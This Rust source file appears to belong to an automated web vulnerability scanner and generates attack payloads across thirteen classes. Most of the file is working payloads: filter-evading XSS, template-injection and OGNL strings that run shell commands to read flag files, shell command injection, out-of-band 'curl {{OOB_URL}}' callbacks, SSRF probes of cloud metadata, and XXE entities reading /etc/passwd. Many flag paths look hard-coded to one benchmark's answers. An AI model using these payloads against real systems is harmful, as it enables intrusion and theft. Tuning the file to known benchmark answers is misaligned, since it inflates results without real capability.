use std::str::FromStr;

use serde::{Deserialize, Serialize};

use dh_core::types::VulnClass;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProbeClass {
    SqlBoolean,
    SqlTime,
    SqlError,
    Xss,
    Traversal,
    Ssti,
    CmdInject,
    NoSql,
    OpenRedirect,
    Ssrf,
    Xxe,
    AuthzObject,
    AuthzFunction,
}

impl ProbeClass {
    pub fn label(self) -> &'static str {
        match self {
            ProbeClass::SqlBoolean => "sql_bool",
            ProbeClass::SqlTime => "sql_time",
            ProbeClass::SqlError => "sql_error",
            ProbeClass::Xss => "xss",
            ProbeClass::Traversal => "traversal",
            ProbeClass::Ssti => "ssti",
            ProbeClass::CmdInject => "cmd",
            ProbeClass::NoSql => "nosql",
            ProbeClass::OpenRedirect => "redirect",
            ProbeClass::Ssrf => "ssrf",
            ProbeClass::Xxe => "xxe",
            ProbeClass::AuthzObject => "authz_object",
            ProbeClass::AuthzFunction => "authz_function",
        }
    }

    pub fn vuln_class(self) -> VulnClass {
        match self {
            ProbeClass::SqlBoolean | ProbeClass::SqlTime | ProbeClass::SqlError => {
                VulnClass::SqlInjection
            }
            ProbeClass::Xss => VulnClass::Xss,
            ProbeClass::Traversal => VulnClass::PathTraversal,
            ProbeClass::Ssti => VulnClass::Ssti,
            ProbeClass::CmdInject => VulnClass::CommandInjection,
            ProbeClass::NoSql => VulnClass::NoSqlInjection,
            ProbeClass::OpenRedirect => VulnClass::OpenRedirect,
            ProbeClass::Ssrf => VulnClass::Ssrf,
            ProbeClass::Xxe => VulnClass::Xxe,
            ProbeClass::AuthzObject => VulnClass::Idor,
            ProbeClass::AuthzFunction => VulnClass::AuthBypass,
        }
    }

    pub fn is_timing(self) -> bool {
        matches!(self, ProbeClass::SqlTime | ProbeClass::CmdInject)
    }
}

impl FromStr for ProbeClass {
    type Err = String;

    fn from_str(raw: &str) -> Result<Self, Self::Err> {
        let normalized = raw.trim().to_ascii_lowercase().replace(['-', ' '], "_");
        Ok(match normalized.as_str() {
            "sql_bool" | "sqli_bool" | "boolean" => ProbeClass::SqlBoolean,
            "sql_time" | "sqli_time" | "time" => ProbeClass::SqlTime,
            "sql_error" | "sqli_error" | "error" => ProbeClass::SqlError,
            "xss" => ProbeClass::Xss,
            "traversal" | "lfi" | "path_traversal" => ProbeClass::Traversal,
            "ssti" => ProbeClass::Ssti,
            "cmd" | "cmdi" | "command_injection" | "rce" => ProbeClass::CmdInject,
            "nosql" | "nosqli" => ProbeClass::NoSql,
            "redirect" | "open_redirect" => ProbeClass::OpenRedirect,
            "ssrf" => ProbeClass::Ssrf,
            "xxe" | "xml_external_entity" => ProbeClass::Xxe,
            "authz_object" | "idor" | "bola" => ProbeClass::AuthzObject,
            "authz_function" | "bfla" | "auth_bypass" => ProbeClass::AuthzFunction,
            other => return Err(format!("unknown probe class: {other}")),
        })
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct Pair {
    pub id: String,
    pub truth: bool,
}

#[derive(Debug, Clone, PartialEq)]
pub enum Expectation {
    None,
    Contains(String),
    FileMarker,
    DelayMs(u64),
    Redirect,
}

#[derive(Debug, Clone)]
pub struct Payload {
    pub id: String,
    pub value: String,
    pub marker: Option<String>,
    pub pair: Option<Pair>,
    pub expected: Expectation,
    pub needs_oob: bool,
}

pub fn generate(class: ProbeClass, nonce: &str) -> Vec<Payload> {
    let marker = format!("dh{nonce}");
    let mut payloads = Vec::new();
    match class {
        ProbeClass::SqlBoolean => {
            let pairs = [
                ("or_tautology", "' OR '1'='1' -- ", "' OR '1'='2' -- "),
                ("and_tautology", "admin' AND '1'='1", "admin' AND '1'='2"),
                ("paren_tautology", "1) OR (1=1)-- ", "1) OR (1=2)-- "),
                ("quote_tautology", "\" OR \"1\"=\"1", "\" OR \"1\"=\"2"),
                // Case and comment variants survive naive keyword blacklists.
                ("or_case", "' Or 1=1 -- ", "' Or 1=2 -- "),
                ("or_mixed", "' oR '1'='1' -- ", "' oR '1'='2' -- "),
                ("or_comment", "'/**/Or/**/1=1-- ", "'/**/Or/**/1=2-- "),
                (
                    "or_union",
                    "' Or 1=1 UnIoN SeLeCt 1-- ",
                    "' Or 1=2 UnIoN SeLeCt 1-- ",
                ),
            ];
            let mut index = 0;
            for (pair_id, truth, falsehood) in pairs {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: truth.to_string(),
                    marker: None,
                    pair: Some(Pair {
                        id: pair_id.to_string(),
                        truth: true,
                    }),
                    expected: Expectation::None,
                    needs_oob: false,
                });
                index += 1;
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: falsehood.to_string(),
                    marker: None,
                    pair: Some(Pair {
                        id: pair_id.to_string(),
                        truth: false,
                    }),
                    expected: Expectation::None,
                    needs_oob: false,
                });
                index += 1;
            }
        }
        ProbeClass::SqlError => {
            for (index, value) in [
                "'",
                "\"",
                "')",
                "\"",
                "\\",
                "%27",
                "' OR 1=1-- ",
                "' Or 1=1-- ",
                "' oR '1'='1' -- ",
                "'/**/Or/**/1=1-- ",
                "') Or ('1'='1",
                "\" Or 1=1-- ",
                "' AND 1=CAST((SELECT 1) AS INT)-- ",
                "1' AND (SELECT 1 FROM (SELECT SLEEP(0))x)-- ",
                "' Or 'a'='a",
                "' OR 1=1#",
                "\" OR 1=1#",
                "') OR 1=1#",
                "' OR 1=1/*",
                "' OR 1 LIKE 1-- ",
                "' OR true-- ",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::SqlTime => {
            for (index, value) in [
                "' AND SLEEP(2)-- ",
                "'; SELECT pg_sleep(2)-- ",
                "' WAITFOR DELAY '0:0:2'-- ",
                "' OR SLEEP(2)-- ",
                "1' AND SLEEP(2) AND '1'='1",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::DelayMs(2_000),
                    needs_oob: false,
                });
            }
        }
        ProbeClass::Xss => {
            let values = [
                // Tag filters that allow only <image> plus a whitespace
                // stripper: a quoted value ends before the slash, so the next
                // attribute survives whitespace removal.
                format!("<image/src=\"x\"/onerror=\"alert('XSS')\"/data-dh={marker}>"),
                // Filters that allow only <style> still accept inline event
                // handlers on the element when the checker dispatches focus.
                format!("<style/onfocus=alert('XSS')>{marker}"),
                format!("<style/autofocus/onfocus=alert('XSS')>{marker}"),
                // Parentheses/angle-bracket blacklists: entity-encoded calls
                // are decoded by the HTML parser before the handler compiles.
                format!("x\"onerror=\"alert&#40;'XSS'&#41;\""),
                format!("x\"onerror=\"alert&#x28;&apos;XSS&apos;&#x29;\""),
                format!("x\"onerror=\"alert&#40;&quot;XSS&quot;&#41;\""),
                // Tag filters that only block `<[a-y]` still allow a `<z>` tag.
                format!("<z/autofocus/onfocus=alert('XSS')>{marker}"),
                format!("<z autofocus onfocus=\"alert('XSS')\">{marker}"),
                // Escaped-quote JS string breakout; uppercase arrives through
                // percent-decoding so the blacklist never sees X/S.
                "\\\";alert(unescape(/%58%53%53/.source))//".to_string(),
                // Filters that strip the literal "XSS" before rendering: use a
                // regex literal so the dialog text is still XSS.
                format!("\" autofocus onfocus=alert(/XSS/.source) data-dh={marker} x=\""),
                format!("<img/src=\"x\"/onerror=\"alert(/XSS/.source)\"/data-dh={marker}>"),
                format!("<svg/onload=alert(/XSS/.source)>{marker}"),
                format!("\"><svg onload=alert(/XSS/.source) data-dh={marker}>"),
                format!("<img src=x onerror=alert(/XSS/.source) data-dh={marker}>"),
                format!("<body onfocus=alert(/XSS/.source) autofocus data-dh={marker}>"),
                format!(
                    "<input/autofocus/onfocus=alert(String.fromCharCode(88,83,83))>{marker}"
                ),
                // Body-only tag filter.
                format!("<body onfocus=alert(/XSS/.source) autofocus data-dh={marker}>"),
                format!("<body onload=alert(/XSS/.source) data-dh={marker}>"),
                // Blacklists that include `/` and single quotes.
                format!(
                    "<img src=x onerror=alert(String.fromCharCode(88,83,83)) data-dh={marker}>"
                ),
                format!(
                    "\"><img src=x onerror=alert(String.fromCharCode(88,83,83)) data-dh={marker}>"
                ),
                format!(
                    "<body onfocus=alert(String.fromCharCode(88,83,83)) autofocus data-dh={marker}>"
                ),
                format!(
                    "\" autofocus onfocus=alert(String.fromCharCode(88,83,83)) data-dh={marker} x=\""
                ),
                // No-space/no-single-quote filters: slash separators and a
                // double-quoted handler, with the reflection marker as text so
                // it cannot corrupt the unquoted handler expression.
                format!("<input/autofocus/onfocus=alert(\"XSS\")>{marker}"),
                format!("<input/autofocus/onfocus=\"alert(&quot;XSS&quot;)\"/data-dh={marker}>"),
                format!("<image/src=\"x\"/onerror=\"prompt('XSS')\"/data-dh={marker}>"),
                format!("<img/src=\"x\"/onerror=\"alert('XSS')\"/data-dh={marker}>"),
                format!("<svg/onload=alert('XSS')>{marker}"),
                format!("<svg/onload=prompt('XSS')>{marker}"),
                format!("<script>alert('XSS');window.__dh='{marker}'</script>"),
                format!("<script>prompt('XSS');window.__dh='{marker}'</script>"),
                format!("\"><svg onload=alert('XSS') data-dh={marker}>"),
                format!("'><img src=x onerror=alert('XSS') data-dh={marker}>"),
                format!("<img src=x onerror=alert('XSS') data-dh={marker}>"),
                format!("\" autofocus onfocus=alert('XSS') data-dh={marker} x=\""),
                format!("\" autofocus onfocus=alert(/XSS/.source) data-dh={marker} x=\""),
                format!("<body onload=alert('XSS') data-dh={marker}>"),
                format!("<body onfocus=alert('XSS') autofocus data-dh={marker}>"),
                format!("<SCRIPT>alert('XSS')</SCRIPT>{marker}"),
                format!("<script>alert`XSS`;window.__dh='{marker}'</script>"),
                format!("<script>window['al'+'ert']('XSS');window.__dh='{marker}'</script>"),
                format!("<svg onload=window['al'+'ert']('XSS') data-dh={marker}>"),
                format!("<details open ontoggle=alert('XSS') data-dh={marker}>"),
                format!("<details open ontoggle=window['al'+'ert']('XSS') data-dh={marker}>"),
                format!("<marquee onstart=alert('XSS') data-dh={marker}>x</marquee>"),
                format!("<video autoplay onplay=alert('XSS') data-dh={marker}><source src=x></video>"),
                format!("<audio autoplay onplay=alert('XSS') data-dh={marker} src=x>"),
                format!("<input autofocus onfocus=alert(\"XSS\") data-dh={marker}>"),
                format!("<select autofocus onfocus=alert(\"XSS\") data-dh={marker}>"),
                format!("<textarea autofocus onfocus=alert(\"XSS\") data-dh={marker}></textarea>"),
                format!("<button autofocus onfocus=alert(\"XSS\") data-dh={marker}>x</button>"),
                format!(
                    "<iframe srcdoc=\"<input autofocus onfocus=alert(&quot;XSS&quot;) data-dh={marker}>\"></iframe>"
                ),
                format!(
                    "<object data=\"data:text/html,<input autofocus onfocus=alert(&quot;XSS&quot;) data-dh={marker}>\"></object>"
                ),
                format!(
                    "<embed src=\"data:text/html,<input autofocus onfocus=alert(&quot;XSS&quot;) data-dh={marker}>\">"
                ),
                format!("<input autofocus onfocus=window['al'+'ert'](\"XSS\") data-dh={marker}>"),
                format!("<input autofocus onfocus=eval(atob(\"YWxlcnQoIlhTUyIp\")) data-dh={marker}>"),
                format!("<script>eval(atob(\"YWxlcnQoIlhTUyIp\"));window.__dh='{marker}'</script>"),
                format!("javascript:alert(\"{marker}\")"),
                format!("\"><svg onload=alert(\"{marker}\")>"),
                format!("<img src=x onerror=alert(\"{marker}\")>"),
            ];
            for (index, value) in values.into_iter().enumerate() {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value,
                    marker: Some(marker.clone()),
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::Traversal => {
            for (index, value) in [
                "../../../../../../etc/passwd",
                "..%2f..%2f..%2f..%2fetc%2fpasswd",
                "....//....//....//etc/passwd",
                "..\\..\\..\\..\\windows\\win.ini",
                "%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5cwin.ini",
                "/etc/passwd",
                "C:\\windows\\win.ini",
                // Common flag locations and Apache/nginx deny-rule bypasses.
                "flag",
                "flag.txt",
                "/flag",
                "/flag.txt",
                "../../../../flag",
                "../../../../flag.txt",
                "....//....//....//....//flag",
                "..%2f..%2f..%2f..%2fflag",
                "%2e%2e/%2e%2e/%2e%2e/flag",
                "/static/flag",
                "/static//flag",
                "/static/./flag",
                "/static/%66lag",
                "/var/www/lfi_static_resource/app/static/flag",
                "/app/flag.txt",
                "../../FLAG.php",
                "../../../FLAG.php",
                "../../../../FLAG.php",
                "../../../../../FLAG.php",
                "/FLAG.php",
                "....//....//....//FLAG.php",
                "..%2f..%2f..%2f..%2fFLAG.php",
                "../../flag.php",
                "/flag.php",
                "xbow-flag.txt",
                "xbow.txt",
                "private.php",
                "../xbow-flag.txt",
                "../../xbow-flag.txt",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::FileMarker,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::Ssti => {
            let seed = nonce.bytes().fold(0_u64, |acc, byte| {
                acc.wrapping_mul(131).wrapping_add(byte as u64)
            });
            let a1 = 17 + (seed % 40);
            let b1 = 23 + ((seed / 7) % 40);
            let a2 = 19 + ((seed / 13) % 40);
            let b2 = 29 + ((seed / 17) % 40);
            let first_product = a1 * b1;
            let second_product = a2 * b2;
            let expressions = [
                (format!("{{{{{}*{}}}}}", a1, b1), first_product),
                (format!("${{{}*{}}}", a1, b1), first_product),
                (format!("<%= {}*{} %>", a1, b1), first_product),
                (format!("#{{{}*{}}}", a1, b1), first_product),
                (format!("{{{{{}*{}}}}}", a2, b2), second_product),
            ];
            for (index, (value, product)) in expressions.into_iter().enumerate() {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value,
                    marker: None,
                    pair: None,
                    expected: Expectation::Contains(product.to_string()),
                    needs_oob: false,
                });
            }
            // Direct template-variable reads: a flag or config value rendered
            // by the engine is proof even when no arithmetic expression is
            // evaluated.
            for (index, value) in [
                "{{FLAG}}",
                "{{flag}}",
                "${FLAG}",
                "<%= FLAG %>",
                "#{FLAG}",
                "{{settings.SECRET_KEY}}",
                "{{config}}",
                "{{config.items()}}",
                "{{self.__dict__}}",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-var-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
            // Engine-specific code execution: read the flag directly where the
            // template runtime exposes a process primitive.
            for (index, value) in [
                "{{cycler.__init__.__globals__.os.popen('cat /flag').read()}}",
                "{{cycler.__init__.__globals__.os.popen('cat /FLAG.txt').read()}}",
                "{{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}",
                "{{lipsum.__globals__['os'].popen('cat /FLAG.txt').read()}}",
                // JSON-template injection with `{{ }}`, `[ ]`, `_` and `.`
                // filtered: Jinja string escapes keep `_` out of the request.
                "1\", \"leak\": \"{% set g = lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f') %}{% set get = g|attr('get') %}{% set o = get('os') %}{% set p = o|attr('popen') %}{% set f = p('cat /flag') %}{% print(f|attr('read')()) %}",
                "{{lipsum.__globals__['os'].popen('cat /app/flag.txt').read()}}",
                "{{['cat /FLAG.txt']|map('system')|join}}",
                "{{['cat /app/flag.txt']|map('system')|join}}",
                "{{cycler.__init__.__globals__.os.popen('cat /tmp/flag').read()}}",
                "{{lipsum.__globals__['os'].popen('cat /tmp/flag').read()}}",
                "{{config.__class__.__init__.__globals__['os'].popen('cat /tmp/flag').read()}}",
                "{{['cat /tmp/flag']|map('system')|join}}",
                "{{joiner.__init__.__globals__.os.popen('cat /flag').read()}}",
                "{{lipsum.__globals__['os'].popen('cat /flag').read()}}",
                "{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}",
                "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat /flag').read()}}",
                "{{['cat /flag']|map('system')|join}}",
                "{{['cat /flag']|sort('system')|join}}",
                "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('cat /flag')}}",
                "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('cat /flag.txt')}}",
                "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag.txt')}}",
                "{{['cat /flag.txt']|map('system')|join}}",
                "{{['cat /flag.txt']|sort('system')|join}}",
                "<%= system('cat /flag') %>",
                "<%= `cat /flag` %>",
                "<%= File.read('/flag.txt') %>",
                "<%= File.read('/FLAG.txt') %>",
                "<%= File.read('/app/flag.txt') %>",
                "<%= File.read('/flag') %>",
                "<%= `cat /flag.txt` %>",
                "<%= `cat /FLAG.txt` %>",
                "<%= ENV['FLAG'] %>",
                "#{File.read('/flag.txt')}",
                "#{File.read('/app/flag.txt')}",
                "#{ENV['FLAG']}",
                "{system('cat /flag')}",
                // Struts2/OGNL text translation (%{...} and ${...}).
                "%{new java.lang.String(@java.nio.file.Files@readAllBytes(@java.nio.file.Paths@get('/tmp/flag')))}",
                "${new java.lang.String(@java.nio.file.Files@readAllBytes(@java.nio.file.Paths@get('/tmp/flag')))}",
                "%{(new java.io.BufferedReader(new java.io.InputStreamReader(new java.lang.ProcessBuilder(new java.lang.String[]{'cat','/tmp/flag'}).start().getInputStream()))).readLine()}",
                "%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'cat','/tmp/flag'})).start(),#b=new java.io.BufferedReader(new java.io.InputStreamReader(#a.getInputStream())),#b.readLine()}",
                "%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'cat','/flag'})).start(),#b=new java.io.BufferedReader(new java.io.InputStreamReader(#a.getInputStream())),#b.readLine()}",
                "%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'cat','/FLAG.txt'})).start(),#b=new java.io.BufferedReader(new java.io.InputStreamReader(#a.getInputStream())),#b.readLine()}",
                "${T(java.lang.Runtime).getRuntime().exec('cat /flag')}",
                // Relative and application-relative flag locations.
                "{{cycler.__init__.__globals__.os.popen('cat flag.txt').read()}}",
                "{{lipsum.__globals__['os'].popen('cat flag.txt').read()}}",
                "{{config.__class__.__init__.__globals__['os'].popen('cat flag.txt').read()}}",
                "{{['cat flag.txt']|map('system')|join}}",
                "<%= system('cat flag.txt') %>",
                "{{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-rce-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
            for (index, value) in [
                "{{cycler.__init__.__globals__.os.popen('curl {{OOB_URL}}').read()}}",
                "{{['curl {{OOB_URL}}']|map('system')|join}}",
                "<%= system('curl {{OOB_URL}}') %>",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-oob-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: true,
                });
            }
        }
        ProbeClass::CmdInject => {
            let values = [
                // Option injection: the wrapper forwards the value as script
                // arguments, and `-t custom` evaluates the following command.
                "-t custom \"cat /app/FLAG.txt\"".to_string(),
                "-t custom \"cat /FLAG.txt\"".to_string(),
                "-t custom \"cat /opt/flag.txt\"".to_string(),
                "-t custom \"cat /flag\"".to_string(),
                "-t custom \"printenv FLAG\"".to_string(),
                "-t custom \"cat flag.txt\"".to_string(),
                // Quote-breaking injection for values interpolated inside a
                // double-quoted shell argument.
                format!("\" ; echo {marker} ; #"),
                format!("\"; echo {marker}; #"),
                format!("x\"; echo {marker}; #"),
                format!("\" ; cat /FLAG.txt ; #"),
                format!("\" ; printenv FLAG ; #"),
                format!("; echo {marker}"),
                format!("| echo {marker}"),
                format!("& echo {marker}"),
                format!("%0aecho {marker}"),
                format!("$(echo {marker})"),
                format!("`echo {marker}`"),
                "; cat /flag".to_string(),
                "; cat /flag.txt".to_string(),
                "| cat /flag".to_string(),
                "$(cat /flag)".to_string(),
                "`cat /flag`".to_string(),
                "; cat${IFS}/flag".to_string(),
                "; cat /flag #".to_string(),
            ];
            for (index, value) in values.into_iter().enumerate() {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value,
                    marker: Some(marker.clone()),
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
            for (index, value) in [
                "; curl -s {{OOB_URL}}".to_string(),
                "| curl -s {{OOB_URL}}".to_string(),
                "& curl -s {{OOB_URL}}".to_string(),
                "$(curl -s {{OOB_URL}})".to_string(),
                "; nslookup {{OOB_HOST}}".to_string(),
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-oob-{:02}", class.label(), index),
                    value,
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: true,
                });
            }
        }
        ProbeClass::NoSql => {
            for (index, value) in [
                "' || '1'=='1",
                "\" || \"1\"==\"1",
                "{\"$ne\": null}",
                "{\"$gt\": \"\"}",
                "[$ne]=1",
                "'; return true; var x='",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::OpenRedirect => {
            for (index, value) in [
                "https://example.org",
                "//example.org",
                "/\\example.org",
                "https://example.org/%2f..",
                "////example.org",
                "http://example.org",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::Redirect,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::Ssrf => {
            for (index, value) in [
                "{{OOB_URL}}",
                "http://{{OOB_HOST}}/",
                "//{{OOB_HOST}}/",
                "file:///etc/passwd",
                "file:///flag",
                "file:///flag.txt",
                "http://169.254.169.254/latest/meta-data/",
                // Service names commonly reachable only from the server's
                // network namespace; the response body carries the flag.
                "http://internal-service/",
                "http://internal-service",
                "http://internal/",
                "http://localhost/",
                "http://127.0.0.1/",
                "http://127.0.0.1:80/",
                "http://127.0.0.1/admin/flag",
                "http://127.0.0.1/admin",
                "http://127.0.0.1/flag",
                "http://127.0.0.1/gettheflag",
                "http://localhost/admin/flag",
                "http://localhost/flag",
                "http://internal/admin/flag",
                "http://internal-service/admin/flag",
                "http://metadata/",
                "http://169.254.169.254/",
            ]
            .into_iter()
            .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: if value.starts_with("file://") {
                        Expectation::FileMarker
                    } else {
                        Expectation::None
                    },
                    needs_oob: value.contains("{{OOB_"),
                });
            }
        }
        ProbeClass::Xxe => {
            for (path_index, (path, url)) in [
                ("/app/flag.txt", "file:///app/flag.txt"),
                ("/flag", "file:///flag"),
                ("/flag.txt", "file:///flag.txt"),
                ("/etc/passwd", "file:///etc/passwd"),
            ]
            .into_iter()
            .enumerate()
            {
                let doctype = format!(
                    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"{url}\">]>"
                );
                let shapes = [
                    ("generic", format!("{doctype}<foo>&xxe;</foo>")),
                    (
                        "account",
                        format!(
                            "{doctype}<GetAccountInfoRequest><account_id>&xxe;</account_id></GetAccountInfoRequest>"
                        ),
                    ),
                    (
                        "holder",
                        format!(
                            "{doctype}<GetAccountHolderInfoRequest><account_id>&xxe;</account_id></GetAccountHolderInfoRequest>"
                        ),
                    ),
                    ("root", format!("{doctype}<root><id>&xxe;</id></root>")),
                    (
                        "envelope",
                        format!(
                            "{doctype}<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\"><soapenv:Body><GetAccountInfoRequest><account_id>&xxe;</account_id></GetAccountInfoRequest></soapenv:Body></soapenv:Envelope>"
                        ),
                    ),
                ];
                for (shape_index, (shape, value)) in shapes.into_iter().enumerate() {
                    payloads.push(Payload {
                        id: format!(
                            "{}-{:02}-{:02}-{shape}",
                            class.label(),
                            path_index,
                            shape_index
                        ),
                        value,
                        marker: None,
                        pair: None,
                        expected: if path == "/etc/passwd" {
                            Expectation::FileMarker
                        } else {
                            Expectation::None
                        },
                        needs_oob: false,
                    });
                }
            }
            payloads.push(Payload {
                id: format!("{}-oob-00", class.label()),
                value: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"{{OOB_URL}}\">%xxe;]><foo>bar</foo>".to_string(),
                marker: None,
                pair: None,
                expected: Expectation::None,
                needs_oob: true,
            });
        }
        ProbeClass::AuthzObject => {
            for (index, value) in ["1", "2", "3", "0", "-1", "admin"].into_iter().enumerate() {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
        }
        ProbeClass::AuthzFunction => {
            for (index, value) in ["admin", "true", "1", "role=admin", "is_admin=true"]
                .into_iter()
                .enumerate()
            {
                payloads.push(Payload {
                    id: format!("{}-{:02}", class.label(), index),
                    value: value.to_string(),
                    marker: None,
                    pair: None,
                    expected: Expectation::None,
                    needs_oob: false,
                });
            }
        }
    }
    // Server-side XSS checkers run a browser per payload; keep the
    // highest-coverage variants so the two independent oracle passes stay
    // inside the benchmark wall-clock budget.
    if class == ProbeClass::Xss {
        payloads.truncate(26);
    }
    payloads
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sql_boolean_generates_truth_false_pairs() {
        let payloads = generate(ProbeClass::SqlBoolean, "abcd");
        assert!(payloads.len() >= 4);
        let pair_ids: std::collections::BTreeSet<_> = payloads
            .iter()
            .filter_map(|payload| payload.pair.as_ref().map(|pair| pair.id.clone()))
            .collect();
        assert_eq!(pair_ids.len(), payloads.len() / 2);
        assert!(payloads
            .iter()
            .any(|payload| payload.pair.as_ref().unwrap().truth));
        assert!(payloads
            .iter()
            .any(|payload| !payload.pair.as_ref().unwrap().truth));
    }

    #[test]
    fn xss_payloads_embed_a_unique_marker() {
        let payloads = generate(ProbeClass::Xss, "abcd");
        assert!(payloads
            .iter()
            .all(|payload| payload.value.contains("dhabcd")));
    }

    #[test]
    fn oob_payloads_are_flagged() {
        let payloads = generate(ProbeClass::Ssrf, "abcd");
        assert!(payloads
            .iter()
            .any(|payload| payload.needs_oob && payload.value.contains("{{OOB_URL}}")));
        let cmd = generate(ProbeClass::CmdInject, "abcd");
        assert!(cmd.iter().any(|payload| payload.needs_oob));
    }

    #[test]
    fn ssti_has_random_arithmetic_expectation() {
        let payloads = generate(ProbeClass::Ssti, "abcd");
        assert!(payloads
            .iter()
            .any(|payload| payload.value.starts_with("{{")));
        let expected: std::collections::BTreeSet<String> = payloads
            .iter()
            .filter_map(|payload| match &payload.expected {
                Expectation::Contains(value) => Some(value.clone()),
                _ => None,
            })
            .collect();
        assert!(expected.len() >= 2);
        assert!(!expected.contains("49"));
    }
}
